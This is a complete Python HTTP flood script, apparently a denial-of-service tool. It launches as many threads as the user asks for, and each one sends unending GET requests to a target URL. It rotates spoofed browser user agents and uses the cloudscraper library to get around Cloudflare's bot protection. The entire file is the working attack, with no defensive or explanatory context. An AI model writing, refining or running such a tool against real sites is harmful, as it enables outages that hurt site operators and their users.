import threading
import requests
import queue
import random
import os
import sys
import time

# import requests.packages.urllib3
# requests.packages.urllib3.disable_warnings()

import cloudscraper


log_queue = queue.Queue()
threads = []
running = False

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "Mozilla/5.0 (X11; Linux x86_64)",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_2 like Mac OS X)",
    "Mozilla/5.0 (iPad; CPU OS 14_0 like Mac OS X)",
    "Mozilla/5.0 (Android 11; Mobile)",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64)",
]

request_count_lock = threading.Lock()
request_count = 0

def increment_request_count():
    global request_count
    with request_count_lock:
        request_count += 1
        return request_count


def flood(worker_id, url):
    global running
    scraper = cloudscraper.create_scraper()
    while running:
        try:
            headers = {
                "User-Agent": random.choice(user_agents),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive",
                "Referer": url
            }
            r = scraper.get(url, headers=headers, timeout=5)
            count = increment_request_count()
            log_queue.put(f"[Worker {worker_id}] Sent: {r.status_code} | Total requests: {count}")
        except Exception as e:
            log_queue.put(f"[Worker {worker_id}] Failed: {e}")



def main():
    global running

    if len(sys.argv) < 3:
        print("Usage: python flood.py <url> <threads>")
        sys.exit(1)

    url = sys.argv[1]
    try:
        thread_count = int(sys.argv[2])
    except ValueError:
        print("Invalid thread count")
        sys.exit(1)

    print("Proxies disabled.")
    running = True
    print(f"Started {thread_count} threads to {url} with direct connection")

    for i in range(thread_count):
        t = threading.Thread(target=flood, args=(i + 1, url), daemon=True)
        t.start()
        threads.append(t)

    try:
        while running:
            while not log_queue.empty():
                msg = log_queue.get()
                print(msg)
            time.sleep(0.1)
    except KeyboardInterrupt:
        print("\nStopping...")
        running = False
        time.sleep(1)

if __name__ == "__main__":
    main()
